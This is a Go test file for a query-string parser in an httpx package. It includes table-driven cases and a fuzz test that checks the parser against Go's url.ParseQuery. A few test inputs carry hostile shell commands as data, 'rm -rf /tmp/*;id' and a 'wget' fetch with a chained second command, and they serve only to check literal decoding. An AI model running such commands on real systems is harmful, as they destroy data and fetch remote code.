package httpx

import (
	"net/url"
	"reflect"
	"strings"
	"testing"
)

func TestFields(t *testing.T) {
	for in, want := range map[string]url.Values{
		"":                                      {},
		"a=1&b=2&a=3":                           {"a": {"1", "3"}, "b": {"2"}},
		"cmd=rm -rf /tmp/*;id":                  {"cmd": {"rm -rf /tmp/*;id"}},
		"cmd=wget+http://h/x;%69d&next=%2Fa%3b": {"cmd": {"wget http://h/x;id"}, "next": {"/a;"}},
		"p=100%&q=%zz&r=%4":                     {"p": {"100%"}, "q": {"%zz"}, "r": {"%4"}},
		"&&a&=x&b==":                            {"a": {""}, "b": {"="}},
	} {
		if got := Fields(in); !reflect.DeepEqual(got, want) {
			t.Errorf("%q: %q, not %q", in, got, want)
		}
	}
	if n := len(Fields(strings.Repeat("a=1&", 5000))["a"]); n != maxFields {
		t.Errorf("%d fields", n)
	}
}

// What Go's parser takes is read as Go reads it.
func FuzzFields(f *testing.F) {
	for _, s := range []string{"a=1&b=2", "a;b=%3B+x", "%&%2", "=&=&"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, s string) {
		got := Fields(s)
		want, err := url.ParseQuery(s)
		if err != nil || strings.Count(s, "&") >= maxFields {
			return
		}
		delete(want, "") // nobody asks for it
		delete(got, "")
		if !reflect.DeepEqual(got, want) {
			t.Fatalf("%q: %q, not %q", s, got, want)
		}
	})
}
